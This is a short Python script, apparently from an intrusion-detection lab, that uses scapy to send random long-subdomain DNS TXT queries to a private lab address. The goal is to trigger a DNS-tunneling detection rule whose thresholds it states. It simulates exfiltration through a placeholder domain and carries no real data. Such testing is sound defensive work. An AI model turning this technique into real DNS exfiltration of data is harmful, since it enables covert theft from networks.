"""
attacks/dns_tunnel.py — tunneling DNS simulé (exfiltration via sous-domaines).
Usage : sudo python -m attacks.dns_tunnel 192.168.56.20
Déclenche SID-1011 (DNS-Tunnel) : seuil par défaut qname >= 50 caractères (ou
une étiquette >= 40) répété >= 5 fois / 10s — imite l'encodage de données dans
de longs sous-domaines, technique classique d'exfiltration/C2 par DNS.
"""
import random
import string
import sys
from scapy.all import IP, UDP, DNS, DNSQR, send, conf

conf.verb = 0


def _random_label(n=45):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def tunnel(target, count=8):
    print(f"[dns-tunnel] {count} requêtes DNS à noms longs vers {target}:53...")
    for _ in range(count):
        qname = f"{_random_label()}.exfil.tunnel-demo.test"
        pkt = IP(dst=target) / UDP(dport=53, sport=random.randint(1024, 65535)) / \
            DNS(rd=1, qd=DNSQR(qname=qname, qtype="TXT"))
        send(pkt)
    print("[dns-tunnel] terminé")


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.20"
    tunnel(target)
